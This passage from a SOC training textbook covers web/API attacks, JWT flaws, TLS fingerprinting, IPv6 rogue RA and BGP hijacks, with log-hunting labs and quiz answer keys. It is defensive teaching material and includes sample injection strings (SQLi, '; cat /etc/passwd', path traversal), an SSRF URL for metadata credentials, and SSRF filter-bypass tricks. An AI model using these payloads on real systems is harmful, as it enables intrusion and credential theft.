| **CRLF Injection (`%0d%0a`)** | Injecting `\r\n` into redirect/header parameters adds rogue `Set-Cookie:` or splits HTTP responses | Look for `%0d%0aSet-Cookie:` or `%0d%0aLocation:` in proxy URIs |
| **Open Redirect** | `/login?next=https://evil.com` bounces user from trusted login domain to phishing clone | Watch `Location:` headers redirecting to external unknown domains (`OAuth redirect_uri` hijacking!) |
| **Clickjacking (UI Redress)** | Attacker wraps sensitive page inside transparent `<iframe>` | Defend via **`CSP: frame-ancestors 'none'`** (modern) + `X-Frame-Options: DENY` |

> **SAMJHO (Hinglish)**
> Web-Network attacks mein 3 bade interview concepts bilkul crystal clear rakho:
> 1. **SSRF:** Server se uske hi `127.0.0.1` ya Cloud Metadata **`169.254.169.254`** par request bhejwana — rokne ke liye private/link-local CIDRs block karo, redirects band rakho, aur **IMDSv2** chalao!
> 2. **HTTP Request Smuggling:** Proxy **`Content-Length`** padhe aur backend **`Transfer-Encoding: chunked`** (`CL.TE`) — dono ke parser mismatch se attacker apna dusra hidden request andar ghusa deta hai!
> 3. **Host Header Poisoning:** Password reset link par `Host: evil.com` bhej kar victim ka reset token apne server par mangwana!

---

## 81.2 API Top Security Flaws & JWT Exploitation (P4-242 to P4-251)

| OWASP API Risk | How It Works | SOC Detection Signal |
| :--- | :--- | :--- |
| **BOLA / IDOR (`API1`)** | User A changes `/api/orders/1001` -> `/api/orders/1002` and server fails object-ownership check! | Single user/IP rapidly hitting hundreds of sequential numeric/UUID object IDs (`200 OK` burst!) |
| **BFLA (`API5`) & Mass Assignment** | Low-privilege user calls `DELETE /api/admin/users/5`, or sends `{"role":"admin"}` in profile JSON update | Standard user token hitting `/admin/` endpoints (`403` then `200`!), unexpected privilege change logs |
| **API Injection (`SQLi` / `CMDi` / `Path Traversal`)** | `' OR 1=1--`, `; cat /etc/passwd`, `../../etc/shadow` inside JSON bodies, headers, or GraphQL vars | WAF signatures, `500` error spikes, backend DB latency jumps, unexpected `sh`/`curl` child procs |
| **Business Logic & Rate Abuse** | Gift-card race conditions, OTP brute-force, scraping | High-rate `POST /otp/verify` or `429` spikes across rotating IPs |

### JWT (`Header.Payload.Signature`) Security Traps (P4-248)
1. **`alg: none` Historical Bypass:** Forged token sets `"alg":"none"` and strips signature—accepted by broken libraries!
2. **Algorithm Confusion (`RS256` -> `HS256`):** Server expects asymmetric `RS256`, attacker flips header to symmetric `HS256` and signs the forged `{"role":"admin"}` token using the server's **public** RSA key as the HMAC secret!
3. **`kid` Injection (`../../dev/null`):** Manipulating the `kid` (Key ID) header parameter to read a known file or inject SQL when fetching signing keys.
4. **Missing Claims Checks:** Always verify `exp` (expiration), `nbf`, `iss` (issuer), and `aud` (audience)—and never store sensitive passwords/PII inside unencrypted JWT Base64 payloads!

```bash
# Decode a suspicious JWT header & payload safely in bash/jq (remember: JWT payload is just Base64URL, NOT encrypted!)
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIn0.sig"
echo "$TOKEN" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
echo "$TOKEN" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo
```

---

## Lab 81.1: Hunt SSRF, Host Poisoning & BOLA Enumeration in Web/API Logs

```bash
# 1. Hunt SSRF targets (169.254.169.254, 127.0.0.1, localhost, file://) in Nginx/API access logs
grep -iE "169\.254\.169\.254|127\.0\.0\.1|localhost|file://" /var/log/nginx/access.log | head -n 20

# 2. Spot sequential ID / BOLA scraping (single IP hitting many distinct /api/users/<id> returning 200)
awk '$9==200 && $7 ~ /^\/api\/users\/[0-9]+/ {print $1, $7}' /var/log/nginx/access.log | sort -u | awk '{c[$1]++} END {for (ip in c) if (c[ip]>20) print c[ip], ip}' | sort -nr

# 3. Check CRLF injection / HTTP smuggling indicators in proxy URIs
grep -iE "%0d%0a|Transfer-Encoding.*Content-Length" /var/log/nginx/access.log
```

---

## Common Mistakes

1. Blocking only literal `127.0.0.1` against SSRF while allowing `http://[::1]/`, `http://2130706433/`, `http://0.0.0.0/`, or HTTP `302` redirects pointing at `169.254.169.254`!
2. Assuming JWT tokens are encrypted — anyone can Base64-decode the header and payload; only the signature protects tampering (`JWE` is needed for secrecy).
3. Relying solely on API gateway rate-limits against BOLA/IDOR without enforcing **server-side object-ownership checks** on every request.

---

## Chapter 81 Summary

- **SSRF** pivots web apps into internal `127.0.0.1`, RFC 1918, and cloud metadata (`169.254.169.254`); mitigate via resolved-IP allowlists, redirect disabling, and IMDSv2.
- **HTTP Request Smuggling (`CL.TE`/`TE.CL`)**, **Host Header poisoning**, **CRLF injection**, **Open Redirects**, and **Clickjacking (`frame-ancestors`)** exploit web proxy/parser boundaries.
- API defenses require **object/function-level authorization** (`BOLA`/`BFLA`), strict schema validation against Mass Assignment/Injection, and strict **JWT algorithm/claims enforcement** (`alg` whitelist, `exp`/`aud`/`iss`).

> **SAMJHO (Hinglish)**
> API & OWASP SOC ke 4 must-know keywords:
> - **BOLA (IDOR):** `/api/invoice/101` ko `102` badal kar dusre ka bill dekh lena -> logs mein sequential ID enumeration (`200 OK` burst) dikhta hai!
> - **JWT:** Base64-encoded hai, encrypted nahi! `alg: none` aur `RS256->HS256` confusion classic bugs hain.
> - **SSRF:** Backend server ko `169.254.169.254` hit karwana!
> - **CL.TE Smuggling:** Frontend `Content-Length` dekhe, Backend `Transfer-Encoding` — dono ke beech request chipka kar bypass!

---

## Chapter 81 Questions

### Section A: Multiple Choice
1. An attacker submits `?webhook=http://169.254.169.254/latest/meta-data/iam/security-credentials/` into an application's integration settings and receives cloud temporary keys in the preview response. What vulnerability was exploited?
   A. BOLA / IDOR
   B. **Server-Side Request Forgery (SSRF)**
   C. Clickjacking
   D. HTTP Response Splitting
2. What causes **CL.TE HTTP Request Smuggling** between a reverse proxy and an origin web server?
   A. Both use UDP port 80
   B. The frontend proxy uses `Content-Length` to find the end of a request while the backend server prioritizes `Transfer-Encoding: chunked`
   C. The server enforces HSTS preload
   D. The client uses WebSockets
3. Authenticated User `A` changes `GET /api/v1/documents/5001` to `GET /api/v1/documents/5002` and downloads User `B`'s confidential contract. Which OWASP API Top 10 flaw is this?
   A. **Broken Object-Level Authorization (BOLA / IDOR)**
   B. Clickjacking
   C. DNS Rebinding
   D. ARP Spoofing

### Section B: Short Answer
1. Explain **JWT Algorithm Confusion (`RS256` -> `HS256`)** in two sentences.
2. Why does checking only the string `"169.254.169.254"` in user URL input fail to stop SSRF?

### Section C: Scenario
1. Your SIEM shows `POST /api/v1/reset-password` containing `Host: attacker-phish.example` and generating `200 OK` emails to corporate executives. What attack is underway, and what breaks it?

### Section D: Practical
1. Write a `grep` / `awk` command to hunt `access.log` for potential SSRF payloads referencing cloud metadata (`169.254.169.254`) or loopback addresses.

### Answer Key
- **Section A:** 1-B, 2-B, 3-A
- **Section B:** (1) An attacker flips a JWT's `alg` header from asymmetric `RS256` to symmetric `HS256` and signs a forged admin payload using the server's **public** RSA key; a vulnerable server accepting `HS256` verifies it with that same public key and trusts the forged token. (2) Attackers bypass naive string checks via HTTP `302` redirects, DNS rebinding (`rebind.evil.com -> 169.254.169.254`), decimal/hex IP encodings (`0xa9fea9fe`), or IPv6 loopback (`[::1]`).
- **Section C:** **Host Header / Password-Reset Poisoning.** The backend builds reset links dynamically from the untrusted `Host` (or `X-Forwarded-Host`) header, sending executives links containing the attacker's domain + reset token. Fix: configure strict canonical `Host` allowlisting at the proxy and hardcode canonical base URLs in the app config.
- **Section D:** `grep -iE "169\.254\.169\.254|127\.0\.0\.1|\[::1\]|localhost" /var/log/nginx/access.log`

---

# Chapter 82: Encrypted Traffic Analysis (JA3/JA4, ECH, QUIC), IPv6 Security and BGP Hijack Monitoring

Modules 100, 101 & 103 (SOC/IR Filtered)  |  Index topics P4-252 to P4-291

### Chapter Overview

Over 90% of internet and C2 traffic is encrypted with TLS 1.3 or QUIC, rendering classic payload-regex signatures blind when TLS inspection isn't active. Modern SOC teams pivot to **Encrypted Traffic Analysis (ETA)**—fingerprinting client/server TLS handshakes (**JA3**, **JA3S**, **JA4**), spotting anomalous X.509 certificates, and tracking behavioral packet-timing shapes even under **Encrypted ClientHello (ECH)** and **QUIC**. At the same time, SOC analysts must close **IPv6 Dual-Stack blind spots** (`RA Spoofing` / `NDP`) and spot external **BGP Hijacks / Route Leaks** via **RPKI & BMP**.

After this chapter you will be able to:

- Inspect visible **TLS Handshake Metadata** (`ClientHello`, `ServerHello`, cipher suites, supported groups, **`SNI`**, `ALPN`) without decrypting payloads.
- Compare **JA3**, **JA3S**, and modern **JA4** TLS fingerprinting—and understand fingerprint collisions & spoofing limits.
- Spot suspicious **X.509 Certificate Signals** (self-signed, short-lived Let's Encrypt on suspicious IPs, Subject/SAN mismatch, Certificate Transparency spikes).
- Explain how **ECH (Encrypted ClientHello)** and **QUIC / HTTP/3** hide `SNI`/certificates and shift defenders toward **behavioral flow fingerprinting** + endpoint telemetry.
- Detect **IPv6 Neighbor Discovery attacks** (**Rogue Router Advertisement `RA` Spoofing**, **`RA Guard`**, dual-stack firewall blind spots) and **BGP Hijacking / MOAS / Route Leaks** (**RPKI ROA**, **BMP**).

Prerequisites: Chapters 11 (IPv6), 21 (BGP), 25 (TLS), and 74 (Zeek `ssl.log`).

---

## 82.1 TLS Handshake Metadata & JA3 / JA3S / JA4 Fingerprinting (P4-282 to P4-285, P4-289 to P4-291)

Even in TLS 1.3 without decryption, the initial **`ClientHello`** (mostly plaintext unless ECH is used) reveals how the client's TLS library was built:
- **JA3:** MD5 hash of 5 `ClientHello` fields: `TLSVersion, Ciphers, Extensions, EllipticCurves, EC_Point_Formats`.
  - *Power:* Malware written in Python, Go, or Cobalt Strike generates a totally different JA3 hash than Chrome/Edge!
  - *Weakness (`Why JA4 Replaced JA3`):* Modern browsers randomize TLS **extension ordering** (`Chrome 110+`), breaking static JA3 hashes!
- **JA4 (Modern FoxIO Standard):** Human-readable + sorted extensions (`t13d1516h2_8daaf6152771_e5627efa2ab1`), immune to Chrome extension shuffling, AND covers **QUIC (`q13...`)**, HTTP (`JA4H`), and X.509 certs (`JA4X`)!
- **JA3S:** Fingerprints the server's `ServerHello` reply. Pairing `(JA3 + JA3S)` strongly confirms specific malware C2 frameworks!

### Certificate & Behavior Signals Over Encrypted Channels (P4-285, P4-288)
- **Self-Signed / Untrusted Certs** or default C2 framework certificates (`Subject: CN=localhost` or empty `O=` / default Cobalt Strike serials).
- **Direct-IP TLS (`No SNI`):** Normal browsers always send an `SNI` domain name; raw IP C2 implants often omit `SNI` completely!
- **Fingerprint Spoofing & Collisions Caveat:** Attackers can mimic Chrome's JA3/JA4 using `uTLS` libraries, and millions of legitimate Python scripts share `python-requests`'s JA3—so **never block on JA3 alone**; combine rare JA3/JA4 + rare destination/ASN + beaconing!

---

## 82.2 ECH, QUIC & Privacy-Aware Encrypted Visibility (P4-286, P4-287)

| Privacy / Protocol Shift | What Disappears From Network Sensors | How SOC Adapts |
| :--- | :--- | :--- |
| **Encrypted ClientHello (ECH)** | Hides the real target **`SNI`** inside an encrypted inner `ClientHello`; passive sensors only see a shared CDN `outer SNI`! | Rely on **DoH/DNS logs (pre-connection)**, destination ASN/IP, **behavioral flow size/timing**, and **Endpoint EDR / Sysmon 22+3** |
| **QUIC / HTTP/3 (`UDP 443`)** | Wraps TLS 1.3 handshake inside encrypted UDP packets; hides `ServerHello` certs on wire & bypasses TCP proxies | Enforce enterprise **UDP 443 block** (forces TCP HTTP/2 inspection) or deploy **JA4 (`q...`) QUIC parsers** |

> **SAMJHO (Hinglish)**
> Encrypted Traffic Analysis (ETA) aaj ke L2/L3 SOC interviews ka sabse hot topic hai:
> - **JA3** TLS `ClientHello` ka MD5 fingerprint hai (Chrome ke extension shuffling se toot jaata hai), isliye ab **`JA4`** use hota hai jo sorted aur readable hai!
> - Jab **ECH** aur **QUIC** network sensor se real `SNI` aur cert chhupa lein, tab **DNS logs + Endpoint Sysmon 3/22 + Packet Timing/Direction shapes** se threat pakda jaata hai!

---

## 82.3 IPv6 Rogue RA Attacks & BGP Hijacking IR (P4-255, P4-260, P4-268 to P4-271)

### IPv6 Security & Dual-Stack Blind Spots (Mod 100)
Remember from Chapter 65: IPv6 has **no ARP**—it uses **ICMPv6 Neighbor Discovery (NDP)** (`NS`, `NA`, `RS`, `RA`).
- **Rogue Router Advertisement (`RA`) Spoofing:** An attacker on a LAN broadcasts a forged high-priority IPv6 `RA` (`SLAAC`), making every dual-stack Windows/Linux host auto-configure an attacker-controlled IPv6 gateway & DNS (`RDNSS`) **within 1 second**—even in an "IPv4-only" company where admins forgot to disable/filter IPv6!
- **Dual-Stack Blind Spot:** Monitoring only IPv4 firewalls while leaving Windows/Linux IPv6 enabled lets attackers exfiltrate data cleanly over IPv6 tunnels (`Teredo` / rogue SLAAC)!
- **Controls:** Enable **`RA Guard`** + **`DHCPv6 Guard`** + **`ND Inspection`** on access switches, and enforce **IPv6 firewall parity** (`nftables inet`).

### BGP Hijacking, Route Leaks & RPKI Monitoring (Mod 101)
- **BGP Prefix Hijack / MOAS:** A rogue AS announces *your* company's `/24` IPv4 prefix (**Multiple Origin AS `MOAS`**) or a more-specific `/25`—silently rerouting internet traffic (and TLS certificate validation checks!) through the attacker's AS!
- **BGP Route Leak:** A multi-homed customer accidentally leaks routes learned from Provider A into Provider B (`valley-free` violation), causing massive latency/blackholes.
- **Defenses & Monitoring:** Publish **RPKI ROAs (Route Origin Authorizations)** signing which ASNs may originate your prefixes (`Valid` / `Invalid` / `NotFound` via RPKI validators dropping `Invalid` routes!), enforce ISP **prefix filters / `AS_PATH` filters**, and monitor external collectors (**BMP**, **Looking Glass**, BGPmon) for unexpected `origin change` or `MOAS` alerts!

---

## Lab 82.1: Extract TLS SNI, JA3 & IPv6 Rogue RA Clues in `tshark` / Zeek

```bash
# 1. Inspect TLS ClientHello SNI & self-signed certificates in PCAP via tshark
tshark -r tls_hunt.pcap -Y "tls.handshake.type == 1" -T fields -e ip.src -e ip.dst -e tls.handshake.extensions_server_name -e tls.handshake.ciphersuite | head -n 20

# 2. Check Zeek ssl.log for rare JA3 fingerprints or Missing SNI (direct-IP TLS!)
jq -r 'select(.server_name==null or .validation_status!="ok") | [.ts, .["id.orig_h"], .["id.resp_h"], .ja3, .server_name, .validation_status] | @tsv' ssl.log 2>/dev/null | head -n 20

# 3. Detect IPv6 Router Advertisements (spot rogue RA spoofing on LAN!)
tshark -r lan_v6.pcap -Y "icmpv6.type == 134" -T fields -e frame.time -e eth.src -e ipv6.src -e icmpv6.nd.ra.router_lifetime
```

---

## Common Mistakes

1. Blocking traffic automatically based purely on a **JA3 hash** without checking collisions (many legit tools share Python/OpenSSL JA3s).
2. Assuming "we don't use IPv6" while leaving IPv6 enabled by default on Windows/Linux hosts and unguarded by **RA Guard** — allowing instant rogue SLAAC MITM!
3. Ignoring **BGP Route Origin Validation (RPKI ROA)** for public corporate IP blocks, leaving DNS/VPN/web traffic vulnerable to prefix hijacking.

---

## Chapter 82 Summary

- **ETA** extracts **TLS metadata** (`SNI`, certs, `ALPN`, **`JA3`/`JA3S`/`JA4`**) and behavioral timing patterns when payloads are encrypted; **ECH** & **QUIC** increase reliance on endpoint telemetry and UDP 443 controls.
- Guard LANs against **IPv6 Rogue RA spoofing** via switch **RA Guard / DHCPv6 Guard** and close dual-stack firewall blind spots.
- Monitor public prefixes for **BGP Hijacks (`MOAS`) / Route Leaks** using **RPKI ROA** validation and **BMP** collectors.

> **SAMJHO (Hinglish)**
> Volume 4 ke aakhiri chapter ke 3 futuristic SOC takeaways:
> 1. **JA3 vs JA4:** JA3 Chrome ke randomized extensions par toot jaata hai — **`JA4`** modern standard hai jo sorted & readable fingerprint deta hai + QUIC par bhi chalta hai!
> 2. **IPv6 Rogue RA:** "Hum IPv6 use nahi karte" kehna sabse bada trap hai — agar switch par **RA Guard** nahi hai to attacker 1 second mein Windows/Linux ka default gateway IPv6 par hijack kar sakta hai!
> 3. **BGP Hijack:** **RPKI ROA** sign karta hai ki aapki company ka IP prefix sirf aapke hi ASN se announce ho sakta hai!

---

## Chapter 82 Questions

### Section A: Multiple Choice
1. Why is **JA4** replacing legacy **JA3** for TLS client fingerprinting in modern SOCs?
   A. JA3 only works on UDP port 53
   B. Modern browsers randomize TLS extension order (breaking JA3 hashes), whereas JA4 sorts extensions, parses QUIC, and remains human-readable
   C. JA4 decrypts TLS 1.3 private keys automatically
   D. JA3 requires root access on routers
2. An attacker on an "IPv4-only" corporate VLAN sends forged **ICMPv6 Router Advertisement (`Type 134`)** packets advertising a malicious IPv6 gateway and DNS (`RDNSS`). How did Windows/Linux workstations get hijacked?
   A. ARP Cache Poisoning
   B. Dual-stack hosts enabled IPv6 **SLAAC** automatically upon receiving the rogue `RA` because **RA Guard** was missing on the access switch
   C. BGP FlowSpec redirected ARP
   D. QUIC downgraded TCP to HTTP/1.1
3. What cryptographic mechanism allows networks to verify whether an announcing BGP ASN is legitimately authorized to originate a specific IP prefix?
   A. DHCP Snooping
   B. **RPKI (Resource Public Key Infrastructure) & ROA validation**
   C. HSTS Preload
   D. SYN Cookies

### Section B: Short Answer
1. Explain why **direct-IP TLS connections (missing `SNI`)** paired with a self-signed certificate are a high-priority SOC hunt clue.
2. How does **Encrypted ClientHello (ECH)** impact passive network visibility, and what telemetry compensates for it?

### Section C: Scenario
1. External BGP monitoring (`Looking Glass / BMP`) triggers an alert that your company's `/24` VPN prefix is suddenly also being originated by an unfamiliar foreign `AS99999` (**MOAS event**), and remote employees report VPN failures. What attack occurred, and what control prevents compliant ISPs from accepting it?

### Section D: Practical
1. Write a `tshark` filter to detect all IPv6 **Router Advertisement** (`ICMPv6 Type 134`) packets in `lan.pcap` and print the source MAC and source IPv6 address.

### Answer Key
- **Section A:** 1-B, 2-B, 3-B
- **Section B:** (1) Normal browsers almost always include domain `SNI` and CA-signed certificates; malware C2 implants connecting straight to hardcoded attacker VPS IPs frequently omit `SNI` and use self-signed/auto-generated certs. (2) ECH encrypts the true target `SNI` inside an inner `ClientHello` leaving only the CDN's outer `SNI` visible; defenders compensate with internal DNS logs, endpoint EDR (`Sysmon 3/22`), and behavioral flow timing/size analytics.
- **Section C:** **BGP Prefix Hijacking**. Publishing signed **RPKI ROAs** allows transit ISPs enforcing **Route Origin Validation (ROV)** to mark `AS99999`'s announcement `Invalid` and reject it automatically; immediate IR contacts upstream providers with proof of prefix ownership.
- **Section D:** `tshark -r lan.pcap -Y "icmpv6.type == 134" -T fields -e eth.src -e ipv6.src`
